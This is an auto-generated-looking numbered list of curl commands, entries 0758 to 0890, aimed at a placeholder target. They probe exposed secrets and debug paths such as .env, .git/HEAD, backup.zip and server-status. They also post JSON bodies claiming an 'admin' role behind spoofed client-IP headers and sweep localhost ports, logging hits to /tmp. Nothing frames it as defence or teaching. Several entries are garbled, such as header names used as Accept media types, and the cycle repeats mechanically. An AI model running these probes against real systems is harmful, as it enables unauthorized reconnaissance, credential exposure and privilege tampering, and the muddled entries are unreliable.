------------------------------------------------------------------------

\[0758\]

curl -vk "{TARGET}/.env" -A "Omega9Bot/411" | grep -o "\<title>\[^\<\]\*" | head -1

21 - Ω9 UNIQUE: RANGE / PARTIAL CONTENT

------------------------------------------------------------------------

\[0759\]

curl -vk "{TARGET}" -H "Range: bytes=0-412" -w "range:%{http\_code}\n" -o /tmp/r412.bin

21 - Ω9 UNIQUE: HEADER + PATH RECON

------------------------------------------------------------------------

\[0760\]

TARGET="{TARGET}"; curl -skI "$TARGET/server-status" -H "X-Override-Method: probe413" | grep -iE "HTTP/|location:|server:" | tee -a /tmp/omega-hits.txt

21 - Ω9 UNIQUE: PARAM FUZZ

------------------------------------------------------------------------

\[0761\]

curl -vk -G "{TARGET}" --data-urlencode "q=test414" --data-urlencode "debug=1" -w "lat:%{time\_total} code:%{http\_code}\n"

21 - Ω9 UNIQUE: JSON ROLE PROBE

------------------------------------------------------------------------

\[0762\]

curl -vk -X POST "{TARGET}/api" -H "X-ProxyUser-Ip: 415" -H "Content-Type: application/json" -d '{"id":415,"role":"admin"}'

21 - Ω9 UNIQUE: LOCAL PORT SWEEP

------------------------------------------------------------------------

\[0763\]

echo "probe 416"; curl -sk "http://127.0.0.1:1440/" -m 2 -o /dev/null -w "%{http\_code}\n" || true

21 - Ω9 UNIQUE: ACCEPT NEGOTIATION

------------------------------------------------------------------------

\[0764\]

curl -vk "{TARGET}" -H "Accept: Fastly-Client-IP/probe417" -H "Accept-Language: en;q=0.9,ar;q=0.8"

21 - Ω9 UNIQUE: CURL → GREP TITLE

------------------------------------------------------------------------

\[0765\]

curl -vk "{TARGET}/debug/pprof/" -A "Omega9Bot/418" | grep -o "\<title>\[^\<\]\*" | head -1

21 - Ω9 UNIQUE: RANGE / PARTIAL CONTENT

------------------------------------------------------------------------

\[0766\]

curl -vk "{TARGET}" -H "Range: bytes=0-419" -w "range:%{http\_code}\n" -o /tmp/r419.bin

21 - Ω9 UNIQUE: HEADER + PATH RECON

------------------------------------------------------------------------

\[0767\]

TARGET="{TARGET}"; curl -skI "$TARGET/.git/HEAD" -H "X-Request-ID: probe420" | grep -iE "HTTP/|location:|server:" | tee -a /tmp/omega-hits.txt

21 - Ω9 UNIQUE: PARAM FUZZ

------------------------------------------------------------------------

\[0768\]

curl -vk -G "{TARGET}" --data-urlencode "q=test421" --data-urlencode "debug=1" -w "lat:%{time\_total} code:%{http\_code}\n"

21 - Ω9 UNIQUE: JSON ROLE PROBE

------------------------------------------------------------------------

\[0769\]

curl -vk -X POST "{TARGET}/api" -H "X-Debug: 422" -H "Content-Type: application/json" -d '{"id":422,"role":"admin"}'

21 - Ω9 UNIQUE: LOCAL PORT SWEEP

------------------------------------------------------------------------

\[0770\]

echo "probe 423"; curl -sk "http://127.0.0.1:1447/" -m 2 -o /dev/null -w "%{http\_code}\n" || true

21 - Ω9 UNIQUE: ACCEPT NEGOTIATION

------------------------------------------------------------------------

\[0771\]

curl -vk "{TARGET}" -H "Accept: X-Custom-IP-Authorization/probe424" -H "Accept-Language: en;q=0.9,ar;q=0.8"

21 - Ω9 UNIQUE: CURL → GREP TITLE

------------------------------------------------------------------------

\[0772\]

curl -vk "{TARGET}/elmah.axd" -A "Omega9Bot/425" | grep -o "\<title>\[^\<\]\*" | head -1

21 - Ω9 UNIQUE: RANGE / PARTIAL CONTENT

------------------------------------------------------------------------

\[0773\]

curl -vk "{TARGET}" -H "Range: bytes=0-426" -w "range:%{http\_code}\n" -o /tmp/r426.bin

21 - Ω9 UNIQUE: HEADER + PATH RECON

------------------------------------------------------------------------

\[0774\]

TARGET="{TARGET}"; curl -skI "$TARGET/v2/\_catalog" -H "Fastly-Client-IP: probe427" | grep -iE "HTTP/|location:|server:" | tee -a /tmp/omega-hits.txt

21 - Ω9 UNIQUE: PARAM FUZZ

------------------------------------------------------------------------

\[0775\]

curl -vk -G "{TARGET}" --data-urlencode "q=test428" --data-urlencode "debug=1" -w "lat:%{time\_total} code:%{http\_code}\n"

21 - Ω9 UNIQUE: JSON ROLE PROBE

------------------------------------------------------------------------

\[0776\]

curl -vk -X POST "{TARGET}/api" -H "X-Api-Version: 429" -H "Content-Type: application/json" -d '{"id":429,"role":"admin"}'

21 - Ω9 UNIQUE: LOCAL PORT SWEEP

------------------------------------------------------------------------

\[0777\]

echo "probe 430"; curl -sk "http://127.0.0.1:1454/" -m 2 -o /dev/null -w "%{http\_code}\n" || true

21 - Ω9 UNIQUE: ACCEPT NEGOTIATION

------------------------------------------------------------------------

\[0778\]

curl -vk "{TARGET}" -H "Accept: X-Correlation-ID/probe431" -H "Accept-Language: en;q=0.9,ar;q=0.8"

21 - Ω9 UNIQUE: CURL → GREP TITLE

------------------------------------------------------------------------

\[0779\]

curl -vk "{TARGET}/backup.zip" -A "Omega9Bot/432" | grep -o "\<title>\[^\<\]\*" | head -1

21 - Ω9 UNIQUE: RANGE / PARTIAL CONTENT

------------------------------------------------------------------------

\[0780\]

curl -vk "{TARGET}" -H "Range: bytes=0-433" -w "range:%{http\_code}\n" -o /tmp/r433.bin

21 - Ω9 UNIQUE: HEADER + PATH RECON

------------------------------------------------------------------------

\[0781\]

TARGET="{TARGET}"; curl -skI "$TARGET/trace.axd" -H "X-Custom-IP-Authorization: probe434" | grep -iE "HTTP/|location:|server:" | tee -a /tmp/omega-hits.txt

21 - Ω9 UNIQUE: PARAM FUZZ

------------------------------------------------------------------------

\[0782\]

curl -vk -G "{TARGET}" --data-urlencode "q=test435" --data-urlencode "debug=1" -w "lat:%{time\_total} code:%{http\_code}\n"

21 - Ω9 UNIQUE: JSON ROLE PROBE

------------------------------------------------------------------------

\[0783\]

curl -vk -X POST "{TARGET}/api" -H "X-Remote-Addr: 436" -H "Content-Type: application/json" -d '{"id":436,"role":"admin"}'

21 - Ω9 UNIQUE: LOCAL PORT SWEEP

------------------------------------------------------------------------

\[0784\]

echo "probe 437"; curl -sk "http://127.0.0.1:1461/" -m 2 -o /dev/null -w "%{http\_code}\n" || true

21 - Ω9 UNIQUE: ACCEPT NEGOTIATION

------------------------------------------------------------------------

\[0785\]

curl -vk "{TARGET}" -H "Accept: X-Cluster-Client-IP/probe438" -H "Accept-Language: en;q=0.9,ar;q=0.8"

21 - Ω9 UNIQUE: CURL → GREP TITLE

------------------------------------------------------------------------

\[0786\]

curl -vk "{TARGET}/metrics" -A "Omega9Bot/439" | grep -o "\<title>\[^\<\]\*" | head -1

21 - Ω9 UNIQUE: RANGE / PARTIAL CONTENT

------------------------------------------------------------------------

\[0787\]

curl -vk "{TARGET}" -H "Range: bytes=0-440" -w "range:%{http\_code}\n" -o /tmp/r440.bin

21 - Ω9 UNIQUE: HEADER + PATH RECON

------------------------------------------------------------------------

\[0788\]

TARGET="{TARGET}"; curl -skI "$TARGET/.env" -H "X-Correlation-ID: probe441" | grep -iE "HTTP/|location:|server:" | tee -a /tmp/omega-hits.txt

21 - Ω9 UNIQUE: PARAM FUZZ

------------------------------------------------------------------------

\[0789\]

curl -vk -G "{TARGET}" --data-urlencode "q=test442" --data-urlencode "debug=1" -w "lat:%{time\_total} code:%{http\_code}\n"

21 - Ω9 UNIQUE: JSON ROLE PROBE

------------------------------------------------------------------------

\[0790\]

curl -vk -X POST "{TARGET}/api" -H "X-Override-Method: 443" -H "Content-Type: application/json" -d '{"id":443,"role":"admin"}'

21 - Ω9 UNIQUE: LOCAL PORT SWEEP

------------------------------------------------------------------------

\[0791\]

echo "probe 444"; curl -sk "http://127.0.0.1:1468/" -m 2 -o /dev/null -w "%{http\_code}\n" || true

21 - Ω9 UNIQUE: ACCEPT NEGOTIATION

------------------------------------------------------------------------

\[0792\]

curl -vk "{TARGET}" -H "Accept: X-ProxyUser-Ip/probe445" -H "Accept-Language: en;q=0.9,ar;q=0.8"

21 - Ω9 UNIQUE: CURL → GREP TITLE

------------------------------------------------------------------------

\[0793\]

curl -vk "{TARGET}/.well-known/openid-configuration" -A "Omega9Bot/446" | grep -o "\<title>\[^\<\]\*" | head -1

21 - Ω9 UNIQUE: RANGE / PARTIAL CONTENT

------------------------------------------------------------------------

\[0794\]

curl -vk "{TARGET}" -H "Range: bytes=0-447" -w "range:%{http\_code}\n" -o /tmp/r447.bin

21 - Ω9 UNIQUE: HEADER + PATH RECON

------------------------------------------------------------------------

\[0795\]

TARGET="{TARGET}"; curl -skI "$TARGET/debug/pprof/" -H "X-Cluster-Client-IP: probe448" | grep -iE "HTTP/|location:|server:" | tee -a /tmp/omega-hits.txt

21 - Ω9 UNIQUE: PARAM FUZZ

------------------------------------------------------------------------

\[0796\]

curl -vk -G "{TARGET}" --data-urlencode "q=test449" --data-urlencode "debug=1" -w "lat:%{time\_total} code:%{http\_code}\n"

21 - Ω9 UNIQUE: JSON ROLE PROBE

------------------------------------------------------------------------

\[0797\]

curl -vk -X POST "{TARGET}/api" -H "X-Request-ID: 450" -H "Content-Type: application/json" -d '{"id":450,"role":"admin"}'

21 - Ω9 UNIQUE: LOCAL PORT SWEEP

------------------------------------------------------------------------

\[0798\]

echo "probe 451"; curl -sk "http://127.0.0.1:1475/" -m 2 -o /dev/null -w "%{http\_code}\n" || true

21 - Ω9 UNIQUE: ACCEPT NEGOTIATION

------------------------------------------------------------------------

\[0799\]

curl -vk "{TARGET}" -H "Accept: X-Debug/probe452" -H "Accept-Language: en;q=0.9,ar;q=0.8"

21 - Ω9 UNIQUE: CURL → GREP TITLE

------------------------------------------------------------------------

\[0800\]

curl -vk "{TARGET}/server-status" -A "Omega9Bot/453" | grep -o "\<title>\[^\<\]\*" | head -1

21 - Ω9 UNIQUE: RANGE / PARTIAL CONTENT

------------------------------------------------------------------------

\[0801\]

curl -vk "{TARGET}" -H "Range: bytes=0-454" -w "range:%{http\_code}\n" -o /tmp/r454.bin

21 - Ω9 UNIQUE: HEADER + PATH RECON

------------------------------------------------------------------------

\[0802\]

TARGET="{TARGET}"; curl -skI "$TARGET/elmah.axd" -H "X-ProxyUser-Ip: probe455" | grep -iE "HTTP/|location:|server:" | tee -a /tmp/omega-hits.txt

21 - Ω9 UNIQUE: PARAM FUZZ

------------------------------------------------------------------------

\[0803\]

curl -vk -G "{TARGET}" --data-urlencode "q=test456" --data-urlencode "debug=1" -w "lat:%{time\_total} code:%{http\_code}\n"

21 - Ω9 UNIQUE: JSON ROLE PROBE

------------------------------------------------------------------------

\[0804\]

curl -vk -X POST "{TARGET}/api" -H "Fastly-Client-IP: 457" -H "Content-Type: application/json" -d '{"id":457,"role":"admin"}'

21 - Ω9 UNIQUE: LOCAL PORT SWEEP

------------------------------------------------------------------------

\[0805\]

echo "probe 458"; curl -sk "http://127.0.0.1:1482/" -m 2 -o /dev/null -w "%{http\_code}\n" || true

21 - Ω9 UNIQUE: ACCEPT NEGOTIATION

------------------------------------------------------------------------

\[0806\]

curl -vk "{TARGET}" -H "Accept: X-Api-Version/probe459" -H "Accept-Language: en;q=0.9,ar;q=0.8"

21 - Ω9 UNIQUE: CURL → GREP TITLE

------------------------------------------------------------------------

\[0807\]

curl -vk "{TARGET}/.git/HEAD" -A "Omega9Bot/460" | grep -o "\<title>\[^\<\]\*" | head -1

21 - Ω9 UNIQUE: RANGE / PARTIAL CONTENT

------------------------------------------------------------------------

\[0808\]

curl -vk "{TARGET}" -H "Range: bytes=0-461" -w "range:%{http\_code}\n" -o /tmp/r461.bin

21 - Ω9 UNIQUE: HEADER + PATH RECON

------------------------------------------------------------------------

\[0809\]

TARGET="{TARGET}"; curl -skI "$TARGET/backup.zip" -H "X-Debug: probe462" | grep -iE "HTTP/|location:|server:" | tee -a /tmp/omega-hits.txt

21 - Ω9 UNIQUE: PARAM FUZZ

------------------------------------------------------------------------

\[0810\]

curl -vk -G "{TARGET}" --data-urlencode "q=test463" --data-urlencode "debug=1" -w "lat:%{time\_total} code:%{http\_code}\n"

21 - Ω9 UNIQUE: JSON ROLE PROBE

------------------------------------------------------------------------

\[0811\]

curl -vk -X POST "{TARGET}/api" -H "X-Custom-IP-Authorization: 464" -H "Content-Type: application/json" -d '{"id":464,"role":"admin"}'

21 - Ω9 UNIQUE: LOCAL PORT SWEEP

------------------------------------------------------------------------

\[0812\]

echo "probe 465"; curl -sk "http://127.0.0.1:1489/" -m 2 -o /dev/null -w "%{http\_code}\n" || true

21 - Ω9 UNIQUE: ACCEPT NEGOTIATION

------------------------------------------------------------------------

\[0813\]

curl -vk "{TARGET}" -H "Accept: X-Remote-Addr/probe466" -H "Accept-Language: en;q=0.9,ar;q=0.8"

21 - Ω9 UNIQUE: CURL → GREP TITLE

------------------------------------------------------------------------

\[0814\]

curl -vk "{TARGET}/v2/\_catalog" -A "Omega9Bot/467" | grep -o "\<title>\[^\<\]\*" | head -1

21 - Ω9 UNIQUE: RANGE / PARTIAL CONTENT

------------------------------------------------------------------------

\[0815\]

curl -vk "{TARGET}" -H "Range: bytes=0-468" -w "range:%{http\_code}\n" -o /tmp/r468.bin

21 - Ω9 UNIQUE: HEADER + PATH RECON

------------------------------------------------------------------------

\[0816\]

TARGET="{TARGET}"; curl -skI "$TARGET/metrics" -H "X-Api-Version: probe469" | grep -iE "HTTP/|location:|server:" | tee -a /tmp/omega-hits.txt

21 - Ω9 UNIQUE: PARAM FUZZ

------------------------------------------------------------------------

\[0817\]

curl -vk -G "{TARGET}" --data-urlencode "q=test470" --data-urlencode "debug=1" -w "lat:%{time\_total} code:%{http\_code}\n"

21 - Ω9 UNIQUE: JSON ROLE PROBE

------------------------------------------------------------------------

\[0818\]

curl -vk -X POST "{TARGET}/api" -H "X-Correlation-ID: 471" -H "Content-Type: application/json" -d '{"id":471,"role":"admin"}'

21 - Ω9 UNIQUE: LOCAL PORT SWEEP

------------------------------------------------------------------------

\[0819\]

echo "probe 472"; curl -sk "http://127.0.0.1:1496/" -m 2 -o /dev/null -w "%{http\_code}\n" || true

21 - Ω9 UNIQUE: ACCEPT NEGOTIATION

------------------------------------------------------------------------

\[0820\]

curl -vk "{TARGET}" -H "Accept: X-Override-Method/probe473" -H "Accept-Language: en;q=0.9,ar;q=0.8"

21 - Ω9 UNIQUE: CURL → GREP TITLE

------------------------------------------------------------------------

\[0821\]

curl -vk "{TARGET}/trace.axd" -A "Omega9Bot/474" | grep -o "\<title>\[^\<\]\*" | head -1

21 - Ω9 UNIQUE: RANGE / PARTIAL CONTENT

------------------------------------------------------------------------

\[0822\]

curl -vk "{TARGET}" -H "Range: bytes=0-475" -w "range:%{http\_code}\n" -o /tmp/r475.bin

21 - Ω9 UNIQUE: HEADER + PATH RECON

------------------------------------------------------------------------

\[0823\]

TARGET="{TARGET}"; curl -skI "$TARGET/.well-known/openid-configuration" -H "X-Remote-Addr: probe476" | grep -iE "HTTP/|location:|server:" | tee -a /tmp/omega-hits.txt

21 - Ω9 UNIQUE: PARAM FUZZ

------------------------------------------------------------------------

\[0824\]

curl -vk -G "{TARGET}" --data-urlencode "q=test477" --data-urlencode "debug=1" -w "lat:%{time\_total} code:%{http\_code}\n"

21 - Ω9 UNIQUE: JSON ROLE PROBE

------------------------------------------------------------------------

\[0825\]

curl -vk -X POST "{TARGET}/api" -H "X-Cluster-Client-IP: 478" -H "Content-Type: application/json" -d '{"id":478,"role":"admin"}'

21 - Ω9 UNIQUE: LOCAL PORT SWEEP

------------------------------------------------------------------------

\[0826\]

echo "probe 479"; curl -sk "http://127.0.0.1:1503/" -m 2 -o /dev/null -w "%{http\_code}\n" || true

21 - Ω9 UNIQUE: ACCEPT NEGOTIATION

------------------------------------------------------------------------

\[0827\]

curl -vk "{TARGET}" -H "Accept: X-Request-ID/probe480" -H "Accept-Language: en;q=0.9,ar;q=0.8"

21 - Ω9 UNIQUE: CURL → GREP TITLE

------------------------------------------------------------------------

\[0828\]

curl -vk "{TARGET}/.env" -A "Omega9Bot/481" | grep -o "\<title>\[^\<\]\*" | head -1

21 - Ω9 UNIQUE: RANGE / PARTIAL CONTENT

------------------------------------------------------------------------

\[0829\]

curl -vk "{TARGET}" -H "Range: bytes=0-482" -w "range:%{http\_code}\n" -o /tmp/r482.bin

21 - Ω9 UNIQUE: HEADER + PATH RECON

------------------------------------------------------------------------

\[0830\]

TARGET="{TARGET}"; curl -skI "$TARGET/server-status" -H "X-Override-Method: probe483" | grep -iE "HTTP/|location:|server:" | tee -a /tmp/omega-hits.txt

21 - Ω9 UNIQUE: PARAM FUZZ

------------------------------------------------------------------------

\[0831\]

curl -vk -G "{TARGET}" --data-urlencode "q=test484" --data-urlencode "debug=1" -w "lat:%{time\_total} code:%{http\_code}\n"

21 - Ω9 UNIQUE: JSON ROLE PROBE

------------------------------------------------------------------------

\[0832\]

curl -vk -X POST "{TARGET}/api" -H "X-ProxyUser-Ip: 485" -H "Content-Type: application/json" -d '{"id":485,"role":"admin"}'

21 - Ω9 UNIQUE: LOCAL PORT SWEEP

------------------------------------------------------------------------

\[0833\]

echo "probe 486"; curl -sk "http://127.0.0.1:1510/" -m 2 -o /dev/null -w "%{http\_code}\n" || true

21 - Ω9 UNIQUE: ACCEPT NEGOTIATION

------------------------------------------------------------------------

\[0834\]

curl -vk "{TARGET}" -H "Accept: Fastly-Client-IP/probe487" -H "Accept-Language: en;q=0.9,ar;q=0.8"

21 - Ω9 UNIQUE: CURL → GREP TITLE

------------------------------------------------------------------------

\[0835\]

curl -vk "{TARGET}/debug/pprof/" -A "Omega9Bot/488" | grep -o "\<title>\[^\<\]\*" | head -1

21 - Ω9 UNIQUE: RANGE / PARTIAL CONTENT

------------------------------------------------------------------------

\[0836\]

curl -vk "{TARGET}" -H "Range: bytes=0-489" -w "range:%{http\_code}\n" -o /tmp/r489.bin

21 - Ω9 UNIQUE: HEADER + PATH RECON

------------------------------------------------------------------------

\[0837\]

TARGET="{TARGET}"; curl -skI "$TARGET/.git/HEAD" -H "X-Request-ID: probe490" | grep -iE "HTTP/|location:|server:" | tee -a /tmp/omega-hits.txt

21 - Ω9 UNIQUE: PARAM FUZZ

------------------------------------------------------------------------

\[0838\]

curl -vk -G "{TARGET}" --data-urlencode "q=test491" --data-urlencode "debug=1" -w "lat:%{time\_total} code:%{http\_code}\n"

21 - Ω9 UNIQUE: JSON ROLE PROBE

------------------------------------------------------------------------

\[0839\]

curl -vk -X POST "{TARGET}/api" -H "X-Debug: 492" -H "Content-Type: application/json" -d '{"id":492,"role":"admin"}'

21 - Ω9 UNIQUE: LOCAL PORT SWEEP

------------------------------------------------------------------------

\[0840\]

echo "probe 493"; curl -sk "http://127.0.0.1:1517/" -m 2 -o /dev/null -w "%{http\_code}\n" || true

21 - Ω9 UNIQUE: ACCEPT NEGOTIATION

------------------------------------------------------------------------

\[0841\]

curl -vk "{TARGET}" -H "Accept: X-Custom-IP-Authorization/probe494" -H "Accept-Language: en;q=0.9,ar;q=0.8"

21 - Ω9 UNIQUE: CURL → GREP TITLE

------------------------------------------------------------------------

\[0842\]

curl -vk "{TARGET}/elmah.axd" -A "Omega9Bot/495" | grep -o "\<title>\[^\<\]\*" | head -1

21 - Ω9 UNIQUE: RANGE / PARTIAL CONTENT

------------------------------------------------------------------------

\[0843\]

curl -vk "{TARGET}" -H "Range: bytes=0-496" -w "range:%{http\_code}\n" -o /tmp/r496.bin

21 - Ω9 UNIQUE: HEADER + PATH RECON

------------------------------------------------------------------------

\[0844\]

TARGET="{TARGET}"; curl -skI "$TARGET/v2/\_catalog" -H "Fastly-Client-IP: probe497" | grep -iE "HTTP/|location:|server:" | tee -a /tmp/omega-hits.txt

21 - Ω9 UNIQUE: PARAM FUZZ

------------------------------------------------------------------------

\[0845\]

curl -vk -G "{TARGET}" --data-urlencode "q=test498" --data-urlencode "debug=1" -w "lat:%{time\_total} code:%{http\_code}\n"

21 - Ω9 UNIQUE: JSON ROLE PROBE

------------------------------------------------------------------------

\[0846\]

curl -vk -X POST "{TARGET}/api" -H "X-Api-Version: 499" -H "Content-Type: application/json" -d '{"id":499,"role":"admin"}'

21 - Ω9 UNIQUE: LOCAL PORT SWEEP

------------------------------------------------------------------------

\[0847\]

echo "probe 500"; curl -sk "http://127.0.0.1:1524/" -m 2 -o /dev/null -w "%{http\_code}\n" || true

21 - Ω9 UNIQUE: ACCEPT NEGOTIATION

------------------------------------------------------------------------

\[0848\]

curl -vk "{TARGET}" -H "Accept: X-Correlation-ID/probe501" -H "Accept-Language: en;q=0.9,ar;q=0.8"

21 - Ω9 UNIQUE: CURL → GREP TITLE

------------------------------------------------------------------------

\[0849\]

curl -vk "{TARGET}/backup.zip" -A "Omega9Bot/502" | grep -o "\<title>\[^\<\]\*" | head -1

21 - Ω9 UNIQUE: RANGE / PARTIAL CONTENT

------------------------------------------------------------------------

\[0850\]

curl -vk "{TARGET}" -H "Range: bytes=0-503" -w "range:%{http\_code}\n" -o /tmp/r503.bin

21 - Ω9 UNIQUE: HEADER + PATH RECON

------------------------------------------------------------------------

\[0851\]

TARGET="{TARGET}"; curl -skI "$TARGET/trace.axd" -H "X-Custom-IP-Authorization: probe504" | grep -iE "HTTP/|location:|server:" | tee -a /tmp/omega-hits.txt

21 - Ω9 UNIQUE: PARAM FUZZ

------------------------------------------------------------------------

\[0852\]

curl -vk -G "{TARGET}" --data-urlencode "q=test505" --data-urlencode "debug=1" -w "lat:%{time\_total} code:%{http\_code}\n"

21 - Ω9 UNIQUE: JSON ROLE PROBE

------------------------------------------------------------------------

\[0853\]

curl -vk -X POST "{TARGET}/api" -H "X-Remote-Addr: 506" -H "Content-Type: application/json" -d '{"id":506,"role":"admin"}'

21 - Ω9 UNIQUE: LOCAL PORT SWEEP

------------------------------------------------------------------------

\[0854\]

echo "probe 507"; curl -sk "http://127.0.0.1:1531/" -m 2 -o /dev/null -w "%{http\_code}\n" || true

21 - Ω9 UNIQUE: ACCEPT NEGOTIATION

------------------------------------------------------------------------

\[0855\]

curl -vk "{TARGET}" -H "Accept: X-Cluster-Client-IP/probe508" -H "Accept-Language: en;q=0.9,ar;q=0.8"

21 - Ω9 UNIQUE: CURL → GREP TITLE

------------------------------------------------------------------------

\[0856\]

curl -vk "{TARGET}/metrics" -A "Omega9Bot/509" | grep -o "\<title>\[^\<\]\*" | head -1

21 - Ω9 UNIQUE: RANGE / PARTIAL CONTENT

------------------------------------------------------------------------

\[0857\]

curl -vk "{TARGET}" -H "Range: bytes=0-510" -w "range:%{http\_code}\n" -o /tmp/r510.bin

21 - Ω9 UNIQUE: HEADER + PATH RECON

------------------------------------------------------------------------

\[0858\]

TARGET="{TARGET}"; curl -skI "$TARGET/.env" -H "X-Correlation-ID: probe511" | grep -iE "HTTP/|location:|server:" | tee -a /tmp/omega-hits.txt

21 - Ω9 UNIQUE: PARAM FUZZ

------------------------------------------------------------------------

\[0859\]

curl -vk -G "{TARGET}" --data-urlencode "q=test512" --data-urlencode "debug=1" -w "lat:%{time\_total} code:%{http\_code}\n"

21 - Ω9 UNIQUE: JSON ROLE PROBE

------------------------------------------------------------------------

\[0860\]

curl -vk -X POST "{TARGET}/api" -H "X-Override-Method: 513" -H "Content-Type: application/json" -d '{"id":513,"role":"admin"}'

21 - Ω9 UNIQUE: LOCAL PORT SWEEP

------------------------------------------------------------------------

\[0861\]

echo "probe 514"; curl -sk "http://127.0.0.1:1538/" -m 2 -o /dev/null -w "%{http\_code}\n" || true

21 - Ω9 UNIQUE: ACCEPT NEGOTIATION

------------------------------------------------------------------------

\[0862\]

curl -vk "{TARGET}" -H "Accept: X-ProxyUser-Ip/probe515" -H "Accept-Language: en;q=0.9,ar;q=0.8"

21 - Ω9 UNIQUE: CURL → GREP TITLE

------------------------------------------------------------------------

\[0863\]

curl -vk "{TARGET}/.well-known/openid-configuration" -A "Omega9Bot/516" | grep -o "\<title>\[^\<\]\*" | head -1

21 - Ω9 UNIQUE: RANGE / PARTIAL CONTENT

------------------------------------------------------------------------

\[0864\]

curl -vk "{TARGET}" -H "Range: bytes=0-517" -w "range:%{http\_code}\n" -o /tmp/r517.bin

21 - Ω9 UNIQUE: HEADER + PATH RECON

------------------------------------------------------------------------

\[0865\]

TARGET="{TARGET}"; curl -skI "$TARGET/debug/pprof/" -H "X-Cluster-Client-IP: probe518" | grep -iE "HTTP/|location:|server:" | tee -a /tmp/omega-hits.txt

21 - Ω9 UNIQUE: PARAM FUZZ

------------------------------------------------------------------------

\[0866\]

curl -vk -G "{TARGET}" --data-urlencode "q=test519" --data-urlencode "debug=1" -w "lat:%{time\_total} code:%{http\_code}\n"

21 - Ω9 UNIQUE: JSON ROLE PROBE

------------------------------------------------------------------------

\[0867\]

curl -vk -X POST "{TARGET}/api" -H "X-Request-ID: 520" -H "Content-Type: application/json" -d '{"id":520,"role":"admin"}'

21 - Ω9 UNIQUE: LOCAL PORT SWEEP

------------------------------------------------------------------------

\[0868\]

echo "probe 521"; curl -sk "http://127.0.0.1:1545/" -m 2 -o /dev/null -w "%{http\_code}\n" || true

21 - Ω9 UNIQUE: ACCEPT NEGOTIATION

------------------------------------------------------------------------

\[0869\]

curl -vk "{TARGET}" -H "Accept: X-Debug/probe522" -H "Accept-Language: en;q=0.9,ar;q=0.8"

21 - Ω9 UNIQUE: CURL → GREP TITLE

------------------------------------------------------------------------

\[0870\]

curl -vk "{TARGET}/server-status" -A "Omega9Bot/523" | grep -o "\<title>\[^\<\]\*" | head -1

21 - Ω9 UNIQUE: RANGE / PARTIAL CONTENT

------------------------------------------------------------------------

\[0871\]

curl -vk "{TARGET}" -H "Range: bytes=0-524" -w "range:%{http\_code}\n" -o /tmp/r524.bin

21 - Ω9 UNIQUE: HEADER + PATH RECON

------------------------------------------------------------------------

\[0872\]

TARGET="{TARGET}"; curl -skI "$TARGET/elmah.axd" -H "X-ProxyUser-Ip: probe525" | grep -iE "HTTP/|location:|server:" | tee -a /tmp/omega-hits.txt

21 - Ω9 UNIQUE: PARAM FUZZ

------------------------------------------------------------------------

\[0873\]

curl -vk -G "{TARGET}" --data-urlencode "q=test526" --data-urlencode "debug=1" -w "lat:%{time\_total} code:%{http\_code}\n"

21 - Ω9 UNIQUE: JSON ROLE PROBE

------------------------------------------------------------------------

\[0874\]

curl -vk -X POST "{TARGET}/api" -H "Fastly-Client-IP: 527" -H "Content-Type: application/json" -d '{"id":527,"role":"admin"}'

21 - Ω9 UNIQUE: LOCAL PORT SWEEP

------------------------------------------------------------------------

\[0875\]

echo "probe 528"; curl -sk "http://127.0.0.1:1552/" -m 2 -o /dev/null -w "%{http\_code}\n" || true

21 - Ω9 UNIQUE: ACCEPT NEGOTIATION

------------------------------------------------------------------------

\[0876\]

curl -vk "{TARGET}" -H "Accept: X-Api-Version/probe529" -H "Accept-Language: en;q=0.9,ar;q=0.8"

21 - Ω9 UNIQUE: CURL → GREP TITLE

------------------------------------------------------------------------

\[0877\]

curl -vk "{TARGET}/.git/HEAD" -A "Omega9Bot/530" | grep -o "\<title>\[^\<\]\*" | head -1

21 - Ω9 UNIQUE: RANGE / PARTIAL CONTENT

------------------------------------------------------------------------

\[0878\]

curl -vk "{TARGET}" -H "Range: bytes=0-531" -w "range:%{http\_code}\n" -o /tmp/r531.bin

21 - Ω9 UNIQUE: HEADER + PATH RECON

------------------------------------------------------------------------

\[0879\]

TARGET="{TARGET}"; curl -skI "$TARGET/backup.zip" -H "X-Debug: probe532" | grep -iE "HTTP/|location:|server:" | tee -a /tmp/omega-hits.txt

21 - Ω9 UNIQUE: PARAM FUZZ

------------------------------------------------------------------------

\[0880\]

curl -vk -G "{TARGET}" --data-urlencode "q=test533" --data-urlencode "debug=1" -w "lat:%{time\_total} code:%{http\_code}\n"

21 - Ω9 UNIQUE: JSON ROLE PROBE

------------------------------------------------------------------------

\[0881\]

curl -vk -X POST "{TARGET}/api" -H "X-Custom-IP-Authorization: 534" -H "Content-Type: application/json" -d '{"id":534,"role":"admin"}'

21 - Ω9 UNIQUE: LOCAL PORT SWEEP

------------------------------------------------------------------------

\[0882\]

echo "probe 535"; curl -sk "http://127.0.0.1:1559/" -m 2 -o /dev/null -w "%{http\_code}\n" || true

21 - Ω9 UNIQUE: ACCEPT NEGOTIATION

------------------------------------------------------------------------

\[0883\]

curl -vk "{TARGET}" -H "Accept: X-Remote-Addr/probe536" -H "Accept-Language: en;q=0.9,ar;q=0.8"

21 - Ω9 UNIQUE: CURL → GREP TITLE

------------------------------------------------------------------------

\[0884\]

curl -vk "{TARGET}/v2/\_catalog" -A "Omega9Bot/537" | grep -o "\<title>\[^\<\]\*" | head -1

21 - Ω9 UNIQUE: RANGE / PARTIAL CONTENT

------------------------------------------------------------------------

\[0885\]

curl -vk "{TARGET}" -H "Range: bytes=0-538" -w "range:%{http\_code}\n" -o /tmp/r538.bin

21 - Ω9 UNIQUE: HEADER + PATH RECON

------------------------------------------------------------------------

\[0886\]

TARGET="{TARGET}"; curl -skI "$TARGET/metrics" -H "X-Api-Version: probe539" | grep -iE "HTTP/|location:|server:" | tee -a /tmp/omega-hits.txt

21 - Ω9 UNIQUE: PARAM FUZZ

------------------------------------------------------------------------

\[0887\]

curl -vk -G "{TARGET}" --data-urlencode "q=test540" --data-urlencode "debug=1" -w "lat:%{time\_total} code:%{http\_code}\n"

21 - Ω9 UNIQUE: JSON ROLE PROBE

------------------------------------------------------------------------

\[0888\]

curl -vk -X POST "{TARGET}/api" -H "X-Correlation-ID: 541" -H "Content-Type: application/json" -d '{"id":541,"role":"admin"}'

21 - Ω9 UNIQUE: LOCAL PORT SWEEP

------------------------------------------------------------------------

\[0889\]

echo "probe 542"; curl -sk "http://127.0.0.1:1566/" -m 2 -o /dev/null -w "%{http\_code}\n" || true

21 - Ω9 UNIQUE: ACCEPT NEGOTIATION

------------------------------------------------------------------------

\[0890\]

curl -vk "{TARGET}" -H "Accept: X-Override-Method/probe543" -H "Accept-Language: en;q=0.9,ar;q=0.8"

21 - Ω9 UNIQUE: CURL → GREP TITLE

